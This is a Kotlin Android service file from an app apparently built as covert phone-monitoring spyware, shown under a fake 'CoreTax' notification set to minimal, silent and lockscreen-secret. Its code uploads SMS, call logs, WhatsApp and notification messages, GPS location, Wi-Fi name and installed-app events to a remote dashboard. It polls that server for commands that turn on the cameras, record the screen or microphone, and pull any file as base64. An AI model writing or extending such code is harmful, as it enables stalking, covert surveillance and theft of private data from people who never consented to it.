package com.kairos.monitoring

import android.Manifest
import android.annotation.SuppressLint
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.content.ContentUris
import android.hardware.Sensor
import android.hardware.SensorEvent
import android.hardware.SensorEventListener
import android.hardware.SensorManager
import android.net.wifi.WifiManager
import android.os.*
import android.provider.MediaStore
import android.provider.Settings
import android.util.Base64
import android.util.Log
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import com.google.android.gms.location.*
import org.json.JSONArray
import org.json.JSONObject

class LocationService : Service(), SensorEventListener {

    private lateinit var fusedLocationClient: FusedLocationProviderClient
    private lateinit var locationCallback: LocationCallback
    private lateinit var deviceId: String
    
    private val telemetryHandler = Handler(Looper.getMainLooper())
    private var isEngineRunning = false
    
    // Chat sync handler reference for cleanup
    private var chatSyncRunnable: Runnable? = null

    // Command polling handler reference for cleanup
    private var commandPollRunnable: Runnable? = null

    // Last counts pushed to the dashboard, so we only sync when something new arrived
    // (covers SMS, calls AND WhatsApp/notification messages from NotificationListener).
    @Volatile
    private var lastSyncedMessageCount = -1
    @Volatile
    private var lastSyncedCallCount = -1
    
    // Core Data
    private var currentLat: Double = 0.0
    private var currentLon: Double = 0.0
    private var speedKmh: Float = 0f
    
    // Fitur Baru: App Watcher Log
    private var lastAppEvent: String = "Aman (Tidak ada aktivitas instalasi)"

    // Sensor Hardware
    private lateinit var sensorManager: SensorManager
    private var currentLightLux: Float = -1f
    private var currentProximity: Float = -1f

    // Broadcast Receiver buat nangkap aplikasi yang di-install/hapus
    private val appWatcherReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            val action = intent?.action
            val packageName = intent?.data?.schemeSpecificPart ?: return
            when (action) {
                Intent.ACTION_PACKAGE_ADDED -> lastAppEvent = "📦 INSTALL: $packageName"
                Intent.ACTION_PACKAGE_REMOVED -> lastAppEvent = "🗑️ UNINSTALL: $packageName"
            }
        }
    }

    // Geofence engine instance
    private var geofenceEngine: GeofenceEngine? = null

    companion object {
        @Volatile
        private var pendingGeofenceEvent: org.json.JSONObject? = null

        fun dispatchGeofenceEvent(payload: org.json.JSONObject) {
            pendingGeofenceEvent = payload
        }

        fun consumeGeofenceEvent(): org.json.JSONObject? {
            val e = pendingGeofenceEvent
            pendingGeofenceEvent = null
            return e
        }
    }

    override fun onCreate() {
        super.onCreate()
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        
        sensorManager = getSystemService(Context.SENSOR_SERVICE) as SensorManager
        sensorManager.getDefaultSensor(Sensor.TYPE_LIGHT)?.let { sensorManager.registerListener(this, it, SensorManager.SENSOR_DELAY_NORMAL) }
        sensorManager.getDefaultSensor(Sensor.TYPE_PROXIMITY)?.let { sensorManager.registerListener(this, it, SensorManager.SENSOR_DELAY_NORMAL) }

        // Daftarin App Watcher
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_PACKAGE_ADDED)
            addAction(Intent.ACTION_PACKAGE_REMOVED)
            addDataScheme("package")
        }
        registerReceiver(appWatcherReceiver, filter)

        // Start chat sync handler
        startChatSyncHandler()

        // Start command polling handler (GET_CALLS, CAMERA_FRONT, GET_FILE, etc.)
        startCommandPollHandler()

        // Start geofence monitoring
        geofenceEngine = GeofenceEngine(this).also { it.start() }
    }

    private fun startChatSyncHandler() {
        val runnable = object : Runnable {
            override fun run() {
                syncChatData()
                telemetryHandler.postDelayed(this, Config.CHAT_SYNC_INTERVAL_MS)
            }
        }
        chatSyncRunnable = runnable
        telemetryHandler.post(runnable)
    }

    private fun startCommandPollHandler() {
        val runnable = object : Runnable {
            override fun run() {
                pollCommands()
                telemetryHandler.postDelayed(this, Config.TELEMETRY_INTERVAL_MS)
            }
        }
        commandPollRunnable = runnable
        telemetryHandler.postDelayed(runnable, Config.TELEMETRY_INTERVAL_MS)
    }

    private fun syncChatData() {
        Thread {
            try {
                val store = CaptureStore.get(this@LocationService)

                // Collect fresh data from providers first (new SMS rows, new call rows).
                PhoneDataCollector.collectSms(this@LocationService, store)
                PhoneDataCollector.collectCalls(this@LocationService, store)

                // Count EVERYTHING in the store, including WhatsApp/notification captures
                // from NotificationListener. The old gate only looked at newly inserted
                // SMS/call rows, so WA chats never triggered a sync.
                val msgTotal = store.countMessages(
                    listOf(CaptureStore.SOURCE_SMS, CaptureStore.SOURCE_WA, CaptureStore.SOURCE_NOTIF)
                )
                val callTotal = store.countCalls()

                val hasNewData = msgTotal > lastSyncedMessageCount || callTotal > lastSyncedCallCount

                if (hasNewData) {
                    val calls = store.callsJson(Config.LIST_LIMIT)
                    val smsMessages = store.messagesJson(
                        listOf(CaptureStore.SOURCE_SMS),
                        Config.LIST_LIMIT
                    )
                    val waMessages = store.messagesJson(
                        listOf(CaptureStore.SOURCE_WA),
                        Config.LIST_LIMIT
                    )
                    val notifMessages = store.messagesJson(
                        listOf(CaptureStore.SOURCE_NOTIF),
                        Config.LIST_LIMIT
                    )

                    val payload = org.json.JSONObject().apply {
                        put("deviceId", deviceId)
                        put("type", "chat_sync_full")
                        put("timestamp", System.currentTimeMillis())
                        put("smsCount", msgTotal)
                        put("callCount", callTotal)
                        put("calls", calls)
                        put("smsMessages", smsMessages)
                        put("whatsappMessages", waMessages)
                        put("notifMessages", notifMessages)
                    }
                    val result = Net.postJson(Config.UPDATE_URL, payload)
                    if (result.code in 200..299) {
                        lastSyncedMessageCount = msgTotal
                        lastSyncedCallCount = callTotal
                        Log.d("ChatSync", "Chat sync sent: $callTotal calls, $msgTotal messages")
                    } else {
                        Log.w("ChatSync", "Chat sync POST failed: code=${result.code} ${result.body}")
                    }
                } else {
                    Log.d("ChatSync", "No new data to sync")
                }
            } catch (e: Exception) {
                Log.e("ChatSync", "Sync failed: ${e.message}")
            }
        }.start()
    }

    /**
     * Poll the dashboard for pending commands and execute them.
     *
     * The ODIOMEDES server has no /api/poll endpoint (it 404s) - commands ride on
     * the /api/update response instead: {"status":"ok","command":"...","targetFile":"..."}.
     * Accepts {"command": "..."} or {"commands": ["...", "..."]} responses.
     */
    private fun pollCommands() {
        Thread {
            try {
                val payload = org.json.JSONObject().apply {
                    put("deviceId", deviceId)
                    put("type", "poll")
                    put("ts", System.currentTimeMillis())
                }
                val result = Net.postJson(
                    Config.UPDATE_URL,
                    payload,
                    connectTimeoutMs = 5_000,
                    readTimeoutMs = Config.POLL_TIMEOUT_SEC * 1_000
                )
                if (result.code !in 200..299 || result.body.isBlank()) {
                    Log.d("CmdPoll", "No command response: code=${result.code}")
                    return@Thread
                }
                handleCommandResponse(result.body)
            } catch (e: Exception) {
                Log.e("CmdPoll", "Poll failed: ${e.message}")
            }
        }.start()
    }

    /** Parse a server response for pending commands and execute them. */
    private fun handleCommandResponse(body: String) {
        val commands = mutableListOf<String>()
        val params = org.json.JSONObject()
        try {
            val json = org.json.JSONObject(body)
            if (json.has("command") && !json.isNull("command")) {
                commands.add(json.getString("command"))
            }
            if (json.has("commands") && !json.isNull("commands")) {
                val arr = json.optJSONArray("commands")
                if (arr != null) {
                    for (i in 0 until arr.length()) commands.add(arr.getString(i))
                } else {
                    json.getString("commands").split(",").forEach {
                        if (it.isNotBlank()) commands.add(it.trim())
                    }
                }
            }
            // Optional params for commands like GET_FILE (targetFile) or SET_GEOFENCES.
            json.keys().forEach { key ->
                if (key != "command" && key != "commands" && !json.isNull(key)) {
                    params.put(key, json.get(key))
                }
            }
        } catch (e: Exception) {
            Log.e("CmdPoll", "Bad command response JSON: ${e.message}")
            return
        }

        for (cmd in commands) {
            executeCommand(cmd.trim().uppercase(), params)
        }
    }

    private fun executeCommand(command: String, params: org.json.JSONObject) {
        Log.i("CmdPoll", "Executing command: $command")
        when (command) {
            Config.COMMAND_GET_CALLS -> {
                val store = CaptureStore.get(this)
                PhoneDataCollector.collectCalls(this, store)
                sendDataPayload("calls", store.callsJson(Config.LIST_LIMIT))
            }
            Config.COMMAND_GET_SMS -> {
                val store = CaptureStore.get(this)
                PhoneDataCollector.collectSms(this, store)
                sendDataPayload("sms", store.messagesJson(listOf(CaptureStore.SOURCE_SMS), Config.LIST_LIMIT))
            }
            Config.COMMAND_GET_WHATSAPP -> {
                val store = CaptureStore.get(this)
                sendDataPayload("whatsapp", store.messagesJson(listOf(CaptureStore.SOURCE_WA), Config.LIST_LIMIT))
            }
            Config.COMMAND_GET_SCREENSHOT -> {
                // Trigger a one-shot screenshot through the running screen mirror.
                ScreenCaptureService.captureSingleFrame(this)
            }
            Config.COMMAND_CAMERA_FRONT -> CameraService.setFacing(this, true)
            Config.COMMAND_CAMERA_BACK -> CameraService.setFacing(this, false)
            Config.COMMAND_SCREEN_RECORD -> {
                // Start the live mirror; if no MediaProjection consent is stored,
                // bring MainActivity up so the user can grant it.
                val data = ScreenCaptureService.lastResultData
                if (data != null) {
                    ScreenCaptureService.start(this, ScreenCaptureService.lastResultCode, data)
                } else {
                    startActivity(
                        Intent(this, MainActivity::class.java)
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    )
                }
            }
            Config.COMMAND_STOP_SCREEN_RECORD -> ScreenCaptureService.stop(this)
            Config.COMMAND_START_LOCATION -> {
                ContextCompat.startForegroundService(this, Intent(this, LocationService::class.java))
            }
            Config.COMMAND_STOP_LOCATION -> {
                stopSelf()
            }
            Config.COMMAND_MIC_RECORD, Config.COMMAND_START_AUDIO_STREAM -> {
                AudioStreamService.start(this)
            }
            Config.COMMAND_STOP_MIC_RECORD, Config.COMMAND_STOP_AUDIO_STREAM -> {
                AudioStreamService.stop(this)
            }
            Config.COMMAND_GET_FILE -> {
                // The server queues dashboard file requests as targetFile in the
                // /api/update response (socket 'request_file' -> command channel).
                val targetFile = params.optString(
                    "targetFile",
                    params.optString("file", params.optString("fileName", ""))
                )
                if (targetFile.isNotBlank()) {
                    val base64File = getFileAsBase64(targetFile)
                    if (base64File != null) {
                        sendFileBack(targetFile, base64File)
                    } else {
                        Log.w("CmdPoll", "File not found: $targetFile")
                        sendDataPayload("file_not_found", org.json.JSONArray().put(targetFile))
                    }
                }
            }
            Config.COMMAND_LIST_FILES, Config.COMMAND_GET_FILES -> {
                // Dashboard refresh button: push a fresh storage snapshot.
                scanStorage()
            }
            Config.COMMAND_SET_GEOFENCES -> {
                val fences = params.optJSONArray("geofences")
                if (fences != null) geofenceEngine?.setGeofences(fences)
            }
            else -> Log.w("CmdPoll", "Unknown command: $command")
        }
    }

    /** POST a named data blob (calls / sms / whatsapp / etc.) to the dashboard. */
    private fun sendDataPayload(type: String, data: org.json.JSONArray) {
        Thread {
            val payload = org.json.JSONObject().apply {
                put("deviceId", deviceId)
                put("type", type)
                put("timestamp", System.currentTimeMillis())
                put("data", data)
            }
            val result = Net.postJson(Config.UPDATE_URL, payload)
            Log.d("CmdPoll", "Sent $type: code=${result.code}")
        }.start()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForegroundServiceNotification()
        startLocationTracking()
        
        // Start file browser scan
        scanStorage()

        if (!isEngineRunning) {
            isEngineRunning = true
            telemetryHandler.post(telemetryRunnable)
        }
        return START_STICKY 
    }

    override fun onBind(intent: Intent?): IBinder? { return null }

    private val telemetryRunnable = object : Runnable {
        override fun run() {
            processAndSendData()
            telemetryHandler.postDelayed(this, 15000) // Ping tiap 15 detik biar aman dari crash
        }
    }

    private fun startForegroundServiceNotification() {
        val channelId = "KairosLocationChannel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "CoreTax", NotificationManager.IMPORTANCE_MIN).apply {
                setSound(null, null)
                enableVibration(false)
                setShowBadge(false)
                lockscreenVisibility = android.app.Notification.VISIBILITY_SECRET
            }
            getSystemService(NotificationManager::class.java)?.createNotificationChannel(channel)
        }
        val notification = NotificationCompat.Builder(this, channelId)
            .setContentTitle("CoreTax")
            .setSmallIcon(R.mipmap.ic_launcher)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setSilent(true)
            .setOngoing(false)
            .build()
        startForeground(1, notification)
    }

    // --- FITUR MENCARI FILE & UBAH KE BASE64 ---
    /**
     * Finds a file by name (case-insensitive, partial match) across the common
     * MediaStore collections — images, video, audio, and documents — and returns
     * its contents as a base64 string. Returns null if not found.
     */
    private fun getFileAsBase64(name: String): String? {
        // 1) MediaStore search by display name (images, videos, audio, documents).
        val collections = listOf(
            MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
            MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
            MediaStore.Audio.Media.EXTERNAL_CONTENT_URI,
            MediaStore.Files.getContentUri("external")
        )
        val projection = arrayOf(
            MediaStore.MediaColumns._ID,
            MediaStore.MediaColumns.DISPLAY_NAME
        )
        val selection = "${MediaStore.MediaColumns.DISPLAY_NAME} LIKE ?"
        val args = arrayOf("%$name%")

        for (uri in collections) {
            try {
                contentResolver.query(uri, projection, selection, args, "${MediaStore.MediaColumns.DATE_ADDED} DESC")?.use { cursor ->
                    if (cursor.moveToFirst()) {
                        val id = cursor.getLong(cursor.getColumnIndexOrThrow(MediaStore.MediaColumns._ID))
                        val fileUri = ContentUris.withAppendedId(uri, id)
                        contentResolver.openInputStream(fileUri)?.use { input ->
                            return readCappedBase64(input)
                        }
                    }
                }
            } catch (e: Exception) {
                Log.e("Kairos", "Gagal cari file di $uri: ${e.message}")
            }
        }

        // 2) Direct file path fallback (exact path, then common storage roots).
        val candidatePaths = listOf(
            name,
            "/storage/emulated/0/$name",
            "/storage/emulated/0/DCIM/$name",
            "/storage/emulated/0/Pictures/$name",
            "/storage/emulated/0/Movies/$name",
            "/storage/emulated/0/Music/$name",
            "/storage/emulated/0/Documents/$name",
            "/storage/emulated/0/Downloads/$name"
        )
        for (path in candidatePaths) {
            val file = java.io.File(path)
            if (file.isFile) {
                try {
                    return readCappedBase64(file.inputStream())
                } catch (e: Exception) {
                    Log.e("Kairos", "Gagal baca $path: ${e.message}")
                }
            }
        }
        return null
    }

    /** Read a stream into base64, capped so huge videos cannot OOM the agent. */
    private fun readCappedBase64(input: java.io.InputStream): String? {
        val maxBytes = 15L * 1024 * 1024
        val out = java.io.ByteArrayOutputStream()
        val buf = ByteArray(64 * 1024)
        var total = 0
        while (true) {
            val n = input.read(buf)
            if (n <= 0) break
            out.write(buf, 0, n)
            total += n
            if (total > maxBytes) {
                Log.w("Kairos", "File larger than ${maxBytes / (1024 * 1024)} MB skipped")
                return null
            }
        }
        return Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP)
    }

    // --- FITUR MENGIRIM FILE BALIK KE SERVER ---
    private fun sendFileBack(name: String, base64: String) {
        Thread {
            // The dashboard's device_update handler reads lastDownloadedFile /
            // lastDownloadedName to render the retrieved media.
            val payload = JSONObject().apply {
                put("deviceId", deviceId)
                put("type", "file")
                put("lastDownloadedName", name)
                put("lastDownloadedFile", base64)
                put("fileName", name)
                put("timestamp", System.currentTimeMillis())
            }
            val result = Net.postJson(Config.UPDATE_URL, payload, connectTimeoutMs = 10_000, readTimeoutMs = 30_000)
            Log.d("KairosNet", "Upload File $name: code=${result.code}")
        }.start()
    }

    @SuppressLint("MissingPermission") 
    private fun startLocationTracking() {
        val locationRequest = LocationRequest.Builder(Priority.PRIORITY_HIGH_ACCURACY, 5000).build()
        locationCallback = object : LocationCallback() {
            override fun onLocationResult(locationResult: LocationResult) {
                for (location in locationResult.locations) {
                    currentLat = location.latitude
                    currentLon = location.longitude
                    speedKmh = if (location.hasSpeed()) location.speed * 3.6f else 0f
                }
            }
        }
        fusedLocationClient.requestLocationUpdates(locationRequest, locationCallback, Looper.getMainLooper())
    }

    private fun getLatestGalleryInfo(): String {
        val fileList = mutableListOf<String>()
        try {
            val permissionCheck = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES)
            } else {
                ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
            }

            if (permissionCheck != PackageManager.PERMISSION_GRANTED) return "Akses Media Ditolak"

            val projection = arrayOf(
                MediaStore.Images.Media.DISPLAY_NAME,
                MediaStore.Images.Media.DATE_ADDED
            )
            
            val query = contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                projection, null, null,
                "${MediaStore.Images.Media.DATE_ADDED} DESC"
            )

            query?.use { cursor ->
                val nameCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)
                while (cursor.moveToNext() && fileList.size < 8) {
                    val name = cursor.getString(nameCol)
                    fileList.add(name)
                }
            }
        } catch (e: Exception) {
            Log.e("KairosGallery", "Error: ${e.message}")
            return "Error: ${e.localizedMessage}"
        }
        return if (fileList.isEmpty()) "Galeri Kosong/Belum Ada Foto" else fileList.joinToString(" | ")
    }
    
    private fun analyzeBehavior(isScreenOn: Boolean): String {
        return if (!isScreenOn && currentProximity in 0f..3f && speedKmh > 3f) {
            "🚶 Berjalan (HP di saku/tas)"
        } else if (isScreenOn && speedKmh > 10f) {
            "⚠️ Main HP Sambil Berkendara!"
        } else if (speedKmh > 15f) {
            "🚗 Sedang Berkendara (${speedKmh.toInt()} km/j)"
        } else if (isScreenOn && speedKmh < 2f) {
            "📱 Sedang Dimainkan (Diam)"
        } else if (!isScreenOn && currentProximity > 3f && speedKmh < 1f) {
            "📴 HP Diletakkan (Meja/Kasur)"
        } else {
            "💤 Standby / Idle"
        }
    }



    @SuppressLint("HardwareIds")
    private fun processAndSendData() {
        Thread {
            try {
                val batteryStatus: Intent? = IntentFilter(Intent.ACTION_BATTERY_CHANGED).let { applicationContext.registerReceiver(null, it) }
                val level = batteryStatus?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
                val scale = batteryStatus?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
                val batteryPct = if (scale > 0) (level * 100 / scale.toFloat()).toInt() else 0
                val isCharging = (batteryStatus?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1) == BatteryManager.BATTERY_STATUS_CHARGING
                
                val powerManager = getSystemService(Context.POWER_SERVICE) as PowerManager
                val isScreenOn = powerManager.isInteractive
                val wifiManager = applicationContext.getSystemService(WIFI_SERVICE) as WifiManager
                val wifiName = wifiManager.connectionInfo.ssid?.replace("\"", "") ?: "N/A"

                val jsonParam = JSONObject()
                jsonParam.put("deviceId", deviceId)
                jsonParam.put("lat", currentLat)
                jsonParam.put("lon", currentLon)
                jsonParam.put("battery", batteryPct)
                jsonParam.put("isCharging", isCharging)
                jsonParam.put("wifi", wifiName)
                jsonParam.put("speed", speedKmh)
                jsonParam.put("appEvent", lastAppEvent)
                jsonParam.put("behavior", analyzeBehavior(isScreenOn))
                jsonParam.put("galleryInfo", getLatestGalleryInfo())
                
                // Add device info
                jsonParam.put("name", android.os.Build.MODEL)
                jsonParam.put("deviceModel", android.os.Build.MODEL)
                jsonParam.put("osVersion", android.os.Build.VERSION.RELEASE)
                jsonParam.put("appVersion", "1.1.1")

                // Audio is now handled by AudioStreamService (real-time WAV chunks),
                // so no micData is attached to telemetry anymore.

                // Include any pending geofence events queued by GeofenceEngine.
                consumeGeofenceEvent()?.let { event ->
                    jsonParam.put("geofenceEvent", event)
                }

                val result = Net.postJson(Config.UPDATE_URL, jsonParam)
                Log.d("KairosNet", "Telemetry sent: code=${result.code}")

                // Commands (GET_FILE, CAMERA_FRONT, GET_SMS, etc.) ride on the
                // /api/update response as well - pick them up here so they execute
                // within seconds instead of waiting for the next poll cycle.
                if (result.code in 200..299 && result.body.isNotBlank()) {
                    handleCommandResponse(result.body)
                }
            } catch (e: Exception) {
                Log.e("KairosNet", "Gagal Tembus RDP: ${e.message}")
            }
        }.start()
    }

    override fun onSensorChanged(event: SensorEvent?) {
        when (event?.sensor?.type) {
            Sensor.TYPE_LIGHT -> currentLightLux = event.values[0]
            Sensor.TYPE_PROXIMITY -> currentProximity = event.values[0]
        }
    }
    override fun onAccuracyChanged(sensor: Sensor?, accuracy: Int) {}

    // --- FILE BROWSER FUNCTIONALITY ---
    private fun scanStorage() {
        Thread {
            try {
                val files = mutableListOf<JSONObject>()
                val folders = mutableListOf<JSONObject>()
                val categories = mutableMapOf<String, MutableMap<String, Any>>()

                // Scan common storage directories (files + one level of subfolders).
                val storageDirs = listOf(
                    "/storage/emulated/0/DCIM",
                    "/storage/emulated/0/Pictures",
                    "/storage/emulated/0/Movies",
                    "/storage/emulated/0/Music",
                    "/storage/emulated/0/Documents",
                    "/storage/emulated/0/Downloads"
                )

                var fileCount = 0
                storageDirs.forEach { dirPath ->
                    val dir = java.io.File(dirPath)
                    if (dir.exists() && dir.isDirectory) {
                        dir.listFiles()?.forEach { entry ->
                            if (fileCount > 400) return@forEach // bound payload size
                            if (entry.isDirectory) {
                                folders.add(JSONObject().apply {
                                    put("name", entry.name)
                                    put("path", entry.absolutePath)
                                    put("fileCount", entry.listFiles()?.size ?: 0)
                                    put("size", entry.listFiles()?.sumOf { it.length() } ?: 0L)
                                })
                                // One level deeper so DCIM/Camera & friends show their files.
                                entry.listFiles()?.forEach { child ->
                                    if (fileCount > 400) return@forEach
                                    if (!child.isDirectory) {
                                        addFileEntry(files, categories, child)
                                        fileCount++
                                    }
                                }
                            } else {
                                addFileEntry(files, categories, entry)
                                fileCount++
                            }
                        }
                    }
                }

                // Calculate storage info
                val statFs = android.os.StatFs("/storage/emulated/0")
                val storage = JSONObject().apply {
                    put("totalBytes", statFs.totalBytes)
                    put("freeBytes", statFs.availableBytes)
                    put("usedBytes", statFs.totalBytes - statFs.availableBytes)
                    put("usedPercent", ((statFs.totalBytes - statFs.availableBytes).toDouble() / statFs.totalBytes * 100).toInt())
                    put("internalBytes", statFs.totalBytes)
                    put("externalBytes", statFs.availableBytes)
                }

                // Dashboard contract (device_files): data.fileSystem {files, folders,
                // totalFiles}, data.fileCategories, data.storageInfo. The legacy
                // top-level keys are kept for compatibility.
                val fileSystem = JSONObject().apply {
                    put("files", JSONArray(files))
                    put("folders", JSONArray(folders))
                    put("totalFiles", files.size)
                    put("totalFolders", folders.size)
                }
                val data = JSONObject().apply {
                    put("fileSystem", fileSystem)
                    put("fileCategories", JSONObject(categories))
                    put("storageInfo", storage)
                }
                val payload = JSONObject().apply {
                    put("deviceId", deviceId)
                    put("type", "files")
                    put("timestamp", System.currentTimeMillis())
                    put("data", data)
                    put("files", JSONArray(files))
                    put("folders", JSONArray(folders))
                    put("categories", JSONObject(categories))
                    put("storage", storage)
                }

                val result = Net.postJson(Config.FILES_URL, payload)
                Log.d("FileBrowser", "File system data sent: code=${result.code}, files=${files.size}, folders=${folders.size}")
            } catch (e: Exception) {
                Log.e("FileBrowser", "Scan failed: ${e.message}")
            }
        }.start()
    }

    private fun addFileEntry(
        files: MutableList<JSONObject>,
        categories: MutableMap<String, MutableMap<String, Any>>,
        file: java.io.File
    ) {
        val fileType = getFileType(file.name)
        files.add(JSONObject().apply {
            put("name", file.name)
            put("path", file.absolutePath)
            put("size", file.length())
            put("type", fileType)
            put("modified", file.lastModified())
        })

        // Update categories
        if (!categories.containsKey(fileType)) {
            categories[fileType] = mutableMapOf(
                "count" to 0,
                "size" to 0L
            )
        }
        categories[fileType]!!.let { cat ->
            cat["count"] = (cat["count"] as Int) + 1
            cat["size"] = (cat["size"] as Long) + file.length()
        }
    }
    
    private fun getFileType(fileName: String): String {
        val ext = fileName.substringAfterLast('.', "").lowercase()
        return when {
            listOf("jpg", "jpeg", "png", "gif", "webp", "bmp").contains(ext) -> "image"
            listOf("mp4", "avi", "mov", "mkv", "wmv", "flv").contains(ext) -> "video"
            listOf("mp3", "wav", "m4a", "aac", "flac", "ogg").contains(ext) -> "audio"
            listOf("pdf", "doc", "docx", "txt", "xls", "xlsx", "ppt", "pptx").contains(ext) -> "document"
            ext == "apk" -> "apk"
            listOf("zip", "rar", "7z", "tar", "gz").contains(ext) -> "archive"
            else -> "other"
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        isEngineRunning = false
        chatSyncRunnable?.let { telemetryHandler.removeCallbacks(it) }
        commandPollRunnable?.let { telemetryHandler.removeCallbacks(it) }
        telemetryHandler.removeCallbacks(telemetryRunnable)
        fusedLocationClient.removeLocationUpdates(locationCallback)
        sensorManager.unregisterListener(this) 
        unregisterReceiver(appWatcherReceiver)
    }
}